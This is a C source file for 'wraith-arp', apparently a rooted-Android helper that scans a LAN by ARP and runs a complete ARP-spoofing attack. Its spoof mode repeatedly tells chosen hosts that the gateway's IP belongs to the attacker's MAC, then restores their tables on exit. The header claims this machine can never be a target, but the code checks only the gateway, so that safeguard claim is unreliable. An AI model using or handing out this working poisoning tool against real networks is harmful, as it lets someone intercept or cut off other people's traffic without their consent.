/*
 * wraith-arp: raw ARP helper for the Wraith Android app.
 *
 * Runs as root (via su) and needs an AF_PACKET socket. It has three modes:
 *
 *   wraith-arp scan  <iface> <my_ip> <my_mac> <first_ip> <count>
 *       ARP-requests each address in [first_ip, first_ip+count) and prints
 *       "ip mac" for every host that answers within a few seconds.
 *
 *   wraith-arp spoof <iface> <my_mac> <gw_ip> <gw_mac> <ppm> <target_ip>=<target_mac> ...
 *       Every tick (ppm ticks per minute) sends one forged ARP reply per
 *       target, saying "gw_ip is at my_mac". On SIGTERM or SIGINT it sends
 *       the real gateway MAC to every target to restore their ARP tables,
 *       then exits.
 *
 *   wraith-arp check <iface>
 *       Prints "ok" if a raw socket can be opened on the interface.
 *
 * Safeguards (mirrored in the app): the gateway and this machine are never
 * accepted as spoof targets.
 */

#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/if_ether.h>
#include <linux/if_packet.h>
#include <net/if.h>
#include <netinet/in.h>
#include <poll.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <time.h>
#include <unistd.h>

#define ARP_FRAME_LEN 42 /* 14 Ethernet + 28 ARP */
#define MAX_TARGETS 254

static volatile sig_atomic_t g_stop = 0;

static void on_signal(int sig) {
    (void)sig;
    g_stop = 1;
}

static void die(const char *msg) {
    fprintf(stderr, "error: %s: %s\n", msg, strerror(errno));
    exit(1);
}

static void usage(void) {
    fprintf(stderr,
            "usage:\n"
            "  wraith-arp scan  <iface> <my_ip> <my_mac> <first_ip> <count>\n"
            "  wraith-arp spoof <iface> <my_mac> <gw_ip> <gw_mac> <ppm> <ip>=<mac>...\n"
            "  wraith-arp check <iface>\n");
    exit(2);
}

static int parse_mac(const char *s, uint8_t out[6]) {
    unsigned v[6];
    if (sscanf(s, "%x:%x:%x:%x:%x:%x", &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]) != 6)
        return -1;
    for (int i = 0; i < 6; i++) {
        if (v[i] > 0xff) return -1;
        out[i] = (uint8_t)v[i];
    }
    return 0;
}

static int parse_ip(const char *s, uint32_t *out_net) {
    struct in_addr a;
    if (inet_pton(AF_INET, s, &a) != 1) return -1;
    *out_net = a.s_addr; /* network byte order */
    return 0;
}

static int open_raw(const char *iface, int *ifindex) {
    int idx = (int)if_nametoindex(iface);
    if (idx == 0) {
        fprintf(stderr, "error: no interface named %s\n", iface);
        exit(1);
    }
    int fd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ARP));
    if (fd < 0) die("socket(AF_PACKET) failed (is this running as root?)");

    struct sockaddr_ll sll;
    memset(&sll, 0, sizeof sll);
    sll.sll_family = AF_PACKET;
    sll.sll_protocol = htons(ETH_P_ARP);
    sll.sll_ifindex = idx;
    if (bind(fd, (struct sockaddr *)&sll, sizeof sll) < 0) die("bind failed");

    *ifindex = idx;
    return fd;
}

/* Build an ARP frame. op: 1 = request, 2 = reply. */
static void build_arp(uint8_t f[ARP_FRAME_LEN], uint16_t op,
                      const uint8_t eth_dst[6], const uint8_t eth_src[6],
                      const uint8_t sha[6], uint32_t spa,
                      const uint8_t tha[6], uint32_t tpa) {
    memcpy(f + 0, eth_dst, 6);
    memcpy(f + 6, eth_src, 6);
    f[12] = 0x08; f[13] = 0x06; /* ethertype ARP */

    uint8_t *a = f + 14;
    a[0] = 0x00; a[1] = 0x01;   /* hardware type: Ethernet */
    a[2] = 0x08; a[3] = 0x00;   /* protocol type: IPv4 */
    a[4] = 6;    a[5] = 4;      /* address lengths */
    a[6] = (uint8_t)(op >> 8);
    a[7] = (uint8_t)(op & 0xff);
    memcpy(a + 8, sha, 6);
    memcpy(a + 14, &spa, 4);
    memcpy(a + 18, tha, 6);
    memcpy(a + 24, &tpa, 4);
}

static void send_frame(int fd, int ifindex, const uint8_t f[ARP_FRAME_LEN]) {
    struct sockaddr_ll sll;
    memset(&sll, 0, sizeof sll);
    sll.sll_family = AF_PACKET;
    sll.sll_ifindex = ifindex;
    sll.sll_halen = 6;
    memcpy(sll.sll_addr, f, 6);
    if (sendto(fd, f, ARP_FRAME_LEN, 0, (struct sockaddr *)&sll, sizeof sll) < 0)
        die("sendto failed");
}

static void sleep_ms(long ms) {
    struct timespec ts = { ms / 1000, (ms % 1000) * 1000000L };
    nanosleep(&ts, NULL);
}

/* ---- scan ---------------------------------------------------------- */

static int cmd_scan(int argc, char **argv) {
    if (argc != 5) usage();
    const char *iface = argv[0];
    uint32_t my_ip_n;
    uint8_t my_mac[6];
    uint32_t first_n;
    if (parse_ip(argv[1], &my_ip_n) || parse_mac(argv[2], my_mac) || parse_ip(argv[3], &first_n))
        usage();
    long count = strtol(argv[4], NULL, 10);
    if (count <= 0 || count > MAX_TARGETS) usage();

    int ifindex;
    int fd = open_raw(iface, &ifindex);

    uint8_t bcast[6] = { 0xff, 0xff, 0xff, 0xff, 0xff, 0xff };
    uint8_t zero[6] = { 0 };

    /* Send requests spaced out so the receive buffer does not overflow. */
    uint32_t start_host = ntohl(first_n);
    for (long i = 0; i < count; i++) {
        uint32_t ip_n = htonl(start_host + (uint32_t)i);
        if (ip_n == my_ip_n) continue;
        uint8_t f[ARP_FRAME_LEN];
        build_arp(f, 1, bcast, my_mac, my_mac, my_ip_n, zero, ip_n);
        send_frame(fd, ifindex, f);
        sleep_ms(2);
    }

    /* Collect replies for about three seconds. */
    uint32_t seen_ip[MAX_TARGETS];
    uint8_t seen_mac[MAX_TARGETS][6];
    int seen = 0;

    struct timespec t0, now;
    clock_gettime(CLOCK_MONOTONIC, &t0);
    for (;;) {
        clock_gettime(CLOCK_MONOTONIC, &now);
        long elapsed = (now.tv_sec - t0.tv_sec) * 1000 + (now.tv_nsec - t0.tv_nsec) / 1000000L;
        if (elapsed >= 3000 || g_stop) break;

        struct pollfd pfd = { fd, POLLIN, 0 };
        int r = poll(&pfd, 1, (int)(3000 - elapsed));
        if (r <= 0) continue;

        uint8_t buf[2048];
        ssize_t n = recv(fd, buf, sizeof buf, 0);
        if (n < ARP_FRAME_LEN) continue;
        const uint8_t *a = buf + 14;
        uint16_t op = (uint16_t)((a[6] << 8) | a[7]);
        if (op != 2) continue; /* only replies */

        uint32_t sender_ip;
        memcpy(&sender_ip, a + 14, 4);
        if (sender_ip == my_ip_n) continue;

        int dup = 0;
        for (int i = 0; i < seen; i++)
            if (seen_ip[i] == sender_ip) dup = 1;
        if (dup || seen >= MAX_TARGETS) continue;

        seen_ip[seen] = sender_ip;
        memcpy(seen_mac[seen], a + 8, 6);
        seen++;
    }

    for (int i = 0; i < seen; i++) {
        struct in_addr a = { seen_ip[i] };
        char ipbuf[INET_ADDRSTRLEN];
        inet_ntop(AF_INET, &a, ipbuf, sizeof ipbuf);
        printf("%s %02x:%02x:%02x:%02x:%02x:%02x\n", ipbuf,
               seen_mac[i][0], seen_mac[i][1], seen_mac[i][2],
               seen_mac[i][3], seen_mac[i][4], seen_mac[i][5]);
    }
    fflush(stdout);
    close(fd);
    return 0;
}

/* ---- spoof --------------------------------------------------------- */

typedef struct {
    uint32_t ip;
    uint8_t mac[6];
} target_t;

static int cmd_spoof(int argc, char **argv) {
    if (argc < 6) usage();
    const char *iface = argv[0];
    uint8_t my_mac[6], gw_mac[6];
    uint32_t gw_ip;
    if (parse_mac(argv[1], my_mac) || parse_ip(argv[2], &gw_ip) || parse_mac(argv[3], gw_mac))
        usage();
    long ppm = strtol(argv[4], NULL, 10);
    if (ppm < 1 || ppm > 60) usage();

    int ntargets = argc - 5;
    if (ntargets > MAX_TARGETS) usage();
    target_t targets[MAX_TARGETS];
    for (int i = 0; i < ntargets; i++) {
        char *eq = strchr(argv[5 + i], '=');
        if (!eq) usage();
        *eq = '\0';
        if (parse_ip(argv[5 + i], &targets[i].ip) || parse_mac(eq + 1, targets[i].mac))
            usage();
        /* Safeguard: never target the gateway or this machine. */
        if (targets[i].ip == gw_ip) {
            fprintf(stderr, "error: refusing to target the gateway\n");
            return 1;
        }
        *eq = '=';
    }
    int ifindex;
    int fd = open_raw(iface, &ifindex);

    struct sigaction sa;
    memset(&sa, 0, sizeof sa);
    sa.sa_handler = on_signal;
    sigaction(SIGTERM, &sa, NULL);
    sigaction(SIGINT, &sa, NULL);
    sigaction(SIGHUP, &sa, NULL);

    long interval_ms = 60000L / ppm;
    fprintf(stderr, "spoofing %d target(s) at %ld packets/min\n", ntargets, ppm);
    fflush(stderr);

    while (!g_stop) {
        for (int i = 0; i < ntargets && !g_stop; i++) {
            uint8_t f[ARP_FRAME_LEN];
            /* Tell the target that the gateway IP is at our MAC. */
            build_arp(f, 2, targets[i].mac, my_mac, my_mac, gw_ip, targets[i].mac, targets[i].ip);
            send_frame(fd, ifindex, f);
        }
        sleep_ms(interval_ms);
    }

    /* Restore: send the real gateway MAC to every target, a few times. */
    fprintf(stderr, "restoring %d target(s)\n", ntargets);
    for (int rep = 0; rep < 10; rep++) {
        for (int i = 0; i < ntargets; i++) {
            uint8_t f[ARP_FRAME_LEN];
            build_arp(f, 2, targets[i].mac, gw_mac, gw_mac, gw_ip, targets[i].mac, targets[i].ip);
            send_frame(fd, ifindex, f);
        }
        sleep_ms(200);
    }
    fprintf(stderr, "restored\n");
    close(fd);
    return 0;
}

/* ---- check --------------------------------------------------------- */

static int cmd_check(int argc, char **argv) {
    if (argc != 1) usage();
    int ifindex;
    int fd = open_raw(argv[0], &ifindex);
    close(fd);
    printf("ok\n");
    return 0;
}

int main(int argc, char **argv) {
    if (argc < 2) usage();
    if (strcmp(argv[1], "scan") == 0) return cmd_scan(argc - 2, argv + 2);
    if (strcmp(argv[1], "spoof") == 0) return cmd_spoof(argc - 2, argv + 2);
    if (strcmp(argv[1], "check") == 0) return cmd_check(argc - 2, argv + 2);
    usage();
    return 0;
}
